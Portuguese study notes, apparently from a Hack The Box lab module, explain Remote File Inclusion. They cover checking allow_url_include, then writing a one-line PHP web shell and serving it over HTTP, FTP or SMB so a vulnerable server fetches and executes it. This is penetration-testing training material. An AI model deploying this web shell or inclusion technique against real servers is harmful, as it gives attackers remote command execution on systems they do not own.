# Remote File Inclusion (RFI)

Tags: Remote Code Execution
Página: 6

Até agora, neste módulo, focamos principalmente na Inclusão de Arquivos Local (LFI). No entanto, em alguns casos, também podemos incluir arquivos remotos, conhecidos como Inclusão de Arquivos Remotos (RFI), se a função vulnerável permitir a inclusão de URLs remotas. Isso permite dois benefícios principais:

1. **Enumeração de portas e aplicativos web apenas locais (SSR)**: Usar a vulnerabilidade para descobrir serviços e aplicações disponíveis localmente no servidor.
2. **Execução remota de código**: Incluir um script malicioso hospedado por nós para executar código remotamente.

### Inclusão de Arquivos Remotos (RFI)

Se uma função vulnerável permite a inclusão de arquivos remotos, podemos hospedar um script malicioso e incluí-lo na página vulnerável para executar funções maliciosas e obter execução remota de código. A tabela a seguir mostra algumas funções que permitem RFI:

| Função | Ler Conteúdo | Executar Código | URL Remoto |
| --- | --- | --- | --- |
| PHP `include()` / `include_once()` | ✅ | ✅ | ✅ |
| PHP `file_get_contents()` | ✅ | ❌ | ✅ |
| Java `import` | ✅ | ✅ | ✅ |
| .NET `@Html.RemotePartial()` | ✅ | ❌ | ✅ |
| .NET `include` | ✅ | ✅ | ✅ |

### Notas:

- **Ler Conteúdo**: Indica se a função pode ler o conteúdo de um arquivo.
- **Executar Código**: Indica se a função pode executar código no arquivo incluído.
- **URL Remoto**: Indica se a função permite a inclusão de URLs remotas.

Quase qualquer vulnerabilidade de RFI também é uma vulnerabilidade de LFI, pois funções que permitem incluir URLs remotas geralmente também permitem incluir locais. No entanto, um LFI pode não ser um RFI por três razões principais:

- A função vulnerável pode não permitir incluir URLs remotas.
- Pode-se controlar apenas parte do nome do arquivo, não o wrapper de protocolo inteiro (ex: http://, ftp://, https://).
- Configurações modernas de servidores web geralmente desativam a inclusão remota de arquivos por padrão.

### Verificar RFI

Em PHP, por exemplo, a inclusão de URLs remotas é considerada prática perigosa e geralmente desativada por padrão. Verificamos se a configuração `allow_url_include` está habilitada através de LFI:

```bash
Gabriel D@htb[/htb]$ echo 'W1BIUF0KCjs7Ozs7Ozs7O...SNIP...4KO2ZmaS5wcmVsb2FkPQo=' | base64 -d | grep allow_url_include
allow_url_include = On
```

Para verificar se a vulnerabilidade de LFI também permite RFI, podemos tentar incluir uma URL remota e verificar se o conteúdo é carregado:

![Untitled](../../../../../../../../attachments/7bf1419b-2f40-4b7a-a1bf-c0b1fe0c64dc/Untitled.png)

Se a inclusão for bem-sucedida e o conteúdo for executado como PHP, isso confirma a vulnerabilidade de RFI.

### Execução Remota de Código com RFI

Para obter execução remota de código, criamos um script PHP malicioso e o hospedamos:

```bash
Gabriel D@htb[/htb]$ echo '<?php system($_GET["cmd"]); ?>' > shell.php
```

**HTTP**

Hospede o script com um servidor HTTP básico:

```bash
Gabriel D@htb[/htb]$ sudo python3 -m http.server <LISTENING_PORT>
```

Inclua o shell remoto:

![Untitled](../../../../../../../../attachments/62973e13-5e86-47a1-8284-311a6fb49180/Untitled.png)

**FTP**

Hospede o script via FTP:

```bash
Gabriel D@htb[/htb]$ sudo python -m pyftpdlib -p 21
```

Inclua o shell remoto:

![Untitled](../../../../../../../../attachments/be8252b2-09db-42cb-915e-2893497c59da/Untitled.png)

**SMB**

Se o servidor estiver no Windows, use o SMB para inclusão remota:

```bash
Gabriel D@htb[/htb]$ impacket-smbserver -smb2support share $(pwd)
```

Inclua o script via SMB:

![Untitled](../../../../../../../../attachments/dc57c90f-5dbb-4916-a550-c195d704bc9a/Untitled.png)

---

Esses são métodos comuns para explorar vulnerabilidades de RFI e obter execução remota de código. É importante testar e ajustar conforme o ambiente específico e as configurações do servidor.